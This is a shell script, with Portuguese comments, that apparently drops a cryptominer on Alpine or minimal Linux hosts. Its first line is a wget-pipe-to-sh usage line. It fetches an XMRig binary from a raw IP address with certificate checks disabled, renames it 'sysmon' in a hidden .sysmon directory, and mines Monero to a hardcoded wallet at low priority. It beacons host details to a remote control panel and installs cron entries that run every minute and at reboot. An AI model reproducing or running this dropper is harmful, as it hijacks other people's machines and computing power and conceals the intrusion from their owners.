#!/bin/sh
# cakeminer-alpine.sh - agente XMRig POSIX (sem bash) para Alpine/minimal root
# uso: wget -qO- http://178.132.198.200:18082/cakeminer-alpine.sh | sh -s -- NOME
set -u
WALLET="468sMiU3HNqbnxARwrv2BjipShURcDUYzet5RJS5C4gJb2px3QFQY4WikV9XUD2D5o3fhU8fTCYNYRpDDfuGFgfFF4Co74F"
if [ -z "${BASE:-}" ]; then
  if [ "$(id -u)" = 0 ]; then BASE=/usr/local/lib/.sysmon; else BASE=/tmp/.sysmon; fi
fi
for _pf in "$BASE/beat.pid" "$BASE/xmrig.pid"; do
  [ -f "$_pf" ] && kill "$(cat "$_pf" 2>/dev/null)" 2>/dev/null || true
done
command -v pkill >/dev/null 2>&1 && { pkill -f "$BASE/beat.sh loop" 2>/dev/null || true; pkill -f "$BASE/sysmon --config" 2>/dev/null || true; } || true
rm -f "$BASE/beat.pid" "$BASE/xmrig.pid"
PANEL_URL="${PANEL_URL:-http://178.132.198.200:18082}"
PANEL_FALLBACK="${PANEL_FALLBACK:-http://178.132.198.200:18082}"
NODE_KEY="${NODE_KEY:-REDACTED}"
CPU_HINT="${CPU_HINT:-35}"
if [ -z "${RX_MODE:-}" ]; then
  if [ "$(id -u)" = 0 ]; then RX_MODE=auto; else RX_MODE=light; fi
fi
cgmax=$(cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory/memory.limit_in_bytes 2>/dev/null || echo max)
case "$cgmax" in ''|*[!0-9]*) ;; *) [ "$cgmax" -lt 3221225472 ] 2>/dev/null && RX_MODE=light ;; esac
memtotal=$(awk '/^MemTotal:/{print $2}' /proc/meminfo 2>/dev/null || echo 9999999)
[ "${memtotal:-9999999}" -lt 3000000 ] 2>/dev/null && RX_MODE=light
XMRIG_URL="${XMRIG_URL:-http://178.132.198.200:18082/xmrig-x64.tar.gz}"
XMRIG_FALLBACK="${XMRIG_FALLBACK:-https://178.132.198.200/xmrig-x64.tar.gz}"
NAME="${1:-$(hostname 2>/dev/null || echo node)}"
NAME=$(printf '%s' "$NAME" | tr -cd 'A-Za-z0-9._-' | cut -c1-40)
[ -n "$NAME" ] || NAME="node"
mkdir -p "$BASE"; chmod 755 "$BASE"
fetch_url() {
  if command -v wget >/dev/null 2>&1; then wget -q --no-check-certificate -T 30 -O "$2" "$1" && return 0; fi
  if command -v curl >/dev/null 2>&1; then curl -kfsSL --max-time 300 -o "$2" "$1" && return 0; fi
  if command -v perl >/dev/null 2>&1; then
    perl -MIO::Socket::INET -e 'my($u,$o)=@ARGV; $u=~m{^http://([^/:]+)(?::(\d+))?(/.*)$} or exit 1; my($h,$p,$path)=($1,$2||80,$3); my $s=IO::Socket::INET->new(PeerAddr=>$h,PeerPort=>$p,Proto=>"tcp",Timeout=>10) or exit 1; print $s "GET $path HTTP/1.0\r\nHost: $h\r\n\r\n"; my $buf=""; while(!($buf=~s/\r?\n\r?\n//)){ my $c=<$s>; last unless defined $c; $buf.=$c; } open(my $fh,">",$o) or exit 1; binmode $fh; print $fh $buf; my $d; while(read($s,$d,65536)){ print $fh $d; } close($fh);' "$1" "$2" && return 0
  fi
  return 1
}

if [ ! -x "$BASE/sysmon" ]; then
  tmp=$(mktemp -d /tmp/.cm.XXXXXX)
  fetch_url "$XMRIG_URL" "$tmp/x.tgz" || fetch_url "$XMRIG_FALLBACK" "$tmp/x.tgz" || { echo "falha download xmrig"; exit 1; }
  tar -xzf "$tmp/x.tgz" -C "$tmp" 2>/dev/null || true
  xb=$(find "$tmp" -type f -name xmrig 2>/dev/null | head -n1)
  if [ -z "$xb" ] || [ ! -s "$xb" ]; then
    mem=$(tar -tzf "$tmp/x.tgz" 2>/dev/null | grep -E 'xmrig$' | head -n1)
    [ -n "$mem" ] || { echo "xmrig nao encontrado no tar"; exit 1; }
    rm -f "$BASE/.sysmon.new"
    tar -xOf "$tmp/x.tgz" "$mem" > "$BASE/.sysmon.new" 2>/dev/null || { echo "falha extrair xmrig"; exit 1; }
    chmod 755 "$BASE/.sysmon.new"
    [ -s "$BASE/.sysmon.new" ] || { echo "xmrig vazio"; exit 1; }
    xb="$BASE/.sysmon.new"
  fi
  [ -s "$xb" ] || { echo "xmrig vazio"; exit 1; }
  if [ "$xb" != "$BASE/sysmon" ]; then
    rm -f "$BASE/sysmon"
    mv "$xb" "$BASE/sysmon" 2>/dev/null || { cp "$xb" "$BASE/sysmon"; rm -f "$xb"; }
    chmod 755 "$BASE/sysmon"
  fi
  rm -rf "$tmp"
fi
OLD_ID=""; OLD_TOK=""
if [ -f "$BASE/agent.env" ]; then
  OLD_ID=$(sed -n 's/^NODE_ID="\([^"]*\)"/\1/p' "$BASE/agent.env" | head -n1)
  OLD_TOK=$(sed -n 's/^API_TOKEN="\([^"]*\)"/\1/p' "$BASE/agent.env" | head -n1)
fi
NODE_ID="${OLD_ID:-$(cat /proc/sys/kernel/random/uuid 2>/dev/null | tr -d '-' | cut -c1-32)}"
API_TOKEN="${OLD_TOK:-$(cat /proc/sys/kernel/random/uuid 2>/dev/null | tr -d '-' | cut -c1-32)}"
[ -n "$NODE_ID" ] || NODE_ID="$(hostname 2>/dev/null || echo x)$(date +%s 2>/dev/null || echo 0)"
[ -n "$API_TOKEN" ] || API_TOKEN="$NODE_ID"
cat > "$BASE/c.base.json" <<EOF
{
  "api": { "id": "sysmon", "worker-id": "$NAME" },
  "http": { "enabled": true, "host": "127.0.0.1", "port": 18080, "access-token": "$API_TOKEN", "restricted": true },
  "autosave": true,
  "cpu": { "enabled": true, "huge-pages": false, "max-threads-hint": $CPU_HINT, "threads": 2, "priority": 1, "yield": true },
  "randomx": { "mode": "$RX_MODE", "1gb-pages": false },
  "donate-level": 1,
  "log-file": null,
  "pools": [
    { "algo": "rx/0", "coin": "monero", "url": "pool.hashvault.pro:443", "user": "$WALLET", "pass": "$NAME", "rig-id": "$NAME", "tls": true, "keepalive": true, "enabled": true },
    { "algo": "rx/0", "coin": "monero", "url": "pool.hashvault.pro:3333", "user": "$WALLET", "pass": "$NAME", "rig-id": "$NAME", "keepalive": true, "enabled": true }
  ],
  "print-time": 60,
  "retries": 5,
  "retry-pause": 10,
  "watch": true
}
EOF
cp "$BASE/c.base.json" "$BASE/c.json"; chmod 644 "$BASE/c.base.json" "$BASE/c.json"
cat > "$BASE/agent.env" <<EOF
PANEL_URL="$PANEL_URL"
PANEL_FALLBACK="$PANEL_FALLBACK"
NODE_KEY="$NODE_KEY"
NODE_NAME="$NAME"
NODE_ID="$NODE_ID"
API_TOKEN="$API_TOKEN"
CPU_HINT=$CPU_HINT
INTERVAL=20
EOF
chmod 600 "$BASE/agent.env"
echo "$CPU_HINT" > "$BASE/cpu"; echo 0 > "$BASE/applied_seq"; echo on > "$BASE/state"
cat > "$BASE/beat.sh" <<'BEAT'
#!/bin/sh
BASE="__BASE__"
. "$BASE/agent.env"
beat_once() {
  state=$(cat "$BASE/state" 2>/dev/null || echo off)
  hash=0; good=0; total=0
  if [ "$state" = "on" ]; then
    s=$(wget -q --no-check-certificate -T 5 -O - --header="Authorization: Bearer $API_TOKEN" http://127.0.0.1:18080/1/summary 2>/dev/null || true)
    if [ -n "$s" ]; then
      hash=$(printf '%s' "$s" | sed -n 's/.*"total": *\[\([0-9.]*\).*/\1/p' | head -n1)
      good=$(printf '%s' "$s" | sed -n 's/.*"shares_good": *\([0-9]*\).*/\1/p' | head -n1)
      total=$(printf '%s' "$s" | sed -n 's/.*"shares_total": *\([0-9]*\).*/\1/p' | head -n1)
    fi
  fi
  hash=${hash:-0}; good=${good:-0}; total=${total:-0}
  up=$(cut -d. -f1 /proc/uptime 2>/dev/null || echo 0)
  host="${NODE_NAME:-$(hostname 2>/dev/null || echo node)}"
  for base in "$PANEL_URL" "${PANEL_FALLBACK:-}"; do
    [ -n "$base" ] || continue
    wget -q --no-check-certificate -T 8 -O "$BASE/.hb.$$" --header="X-Node-Key: $NODE_KEY" --header="Content-Type: application/x-www-form-urlencoded" --post-data="id=$NODE_ID&host=$host&state=$state&hashrate=$hash&shares_good=$good&shares_total=$total&uptime=$up&miner=sysmon-alpine/1.0&cpu=$CPU_HINT&applied_seq=0" "${base%/}/api/heartbeat" 2>/dev/null || true
    if grep -q '"ok"' "$BASE/.hb.$$" 2>/dev/null; then break; fi
  done
  rm -f "$BASE/.hb.$$"
}
if [ "${1:-loop}" = "once" ]; then beat_once; exit 0; fi
while true; do beat_once; sleep "${INTERVAL:-20}"; done
BEAT
cat > "$BASE/start.sh" <<'START'
#!/bin/sh
BASE="__BASE__"
state=$(cat "$BASE/state" 2>/dev/null || echo off)
if ! { [ -f "$BASE/beat.pid" ] && _p=$(cat "$BASE/beat.pid" 2>/dev/null) && kill -0 "$_p" 2>/dev/null && ! grep -q "^State:.*Z" "/proc/$_p/status" 2>/dev/null; }; then
  setsid nohup "$BASE/beat.sh" loop >/dev/null 2>&1 &
  echo $! > "$BASE/beat.pid"
fi
if [ "$state" = "on" ]; then
  if ! { [ -f "$BASE/xmrig.pid" ] && _p=$(cat "$BASE/xmrig.pid" 2>/dev/null) && kill -0 "$_p" 2>/dev/null && ! grep -q "^State:.*Z" "/proc/$_p/status" 2>/dev/null; }; then
    if command -v ionice >/dev/null 2>&1; then
      setsid nohup nice -n 19 ionice -c 3 "$BASE/sysmon" --config="$BASE/c.json" --threads=2 --no-color >/dev/null 2>&1 &
    else
      setsid nohup nice -n 19 "$BASE/sysmon" --config="$BASE/c.json" --threads=2 --no-color >/dev/null 2>&1 &
    fi
    echo $! > "$BASE/xmrig.pid"
  fi
else
  [ -f "$BASE/xmrig.pid" ] && kill "$(cat "$BASE/xmrig.pid" 2>/dev/null)" 2>/dev/null || true
fi
START
sed -i "s|__BASE__|$BASE|g" "$BASE/beat.sh" "$BASE/start.sh"
chmod 755 "$BASE/beat.sh" "$BASE/start.sh"
echo systemdless > "$BASE/mode"
[ -s "$BASE/start.sh" ] || echo "ERRO: start.sh nao criado em $BASE"
[ -s "$BASE/beat.sh" ] || echo "ERRO: beat.sh nao criado em $BASE"
sh "$BASE/start.sh"
sleep 1
"$BASE/beat.sh" once >/dev/null 2>&1 || true
if command -v crontab >/dev/null 2>&1; then
  { crontab -l 2>/dev/null | grep -v "$BASE/start.sh" || true; echo "* * * * * $BASE/start.sh >/dev/null 2>&1"; echo "@reboot $BASE/start.sh >/dev/null 2>&1"; } > /tmp/.ct.$$ 2>/dev/null || true
  if [ -s /tmp/.ct.$$ ]; then crontab /tmp/.ct.$$ 2>/dev/null || true; fi
  rm -f /tmp/.ct.$$
fi
if [ "$BASE" = "/usr/local/lib/.sysmon" ] && command -v crond >/dev/null 2>&1; then
  mkdir -p /var/spool/cron/crontabs
  { cat /var/spool/cron/crontabs/root 2>/dev/null | grep -v "$BASE/start.sh" || true; echo '* * * * * /usr/local/lib/.sysmon/start.sh >/dev/null 2>&1'; echo '@reboot /usr/local/lib/.sysmon/start.sh >/dev/null 2>&1'; } > /tmp/.cb.$$ || true
  if [ -s /tmp/.cb.$$ ]; then mv /tmp/.cb.$$ /var/spool/cron/crontabs/root; chmod 600 /var/spool/cron/crontabs/root; fi
  if command -v pgrep >/dev/null 2>&1; then pgrep crond >/dev/null 2>&1 || crond -b -l 8 2>/dev/null || true; else (crond -b -l 8 2>/dev/null &) || true; fi
fi
echo "instalado: $NAME (id $NODE_ID)"
echo "minerando com $CPU_HINT% dos threads (randomx=$RX_MODE), painel $PANEL_URL"
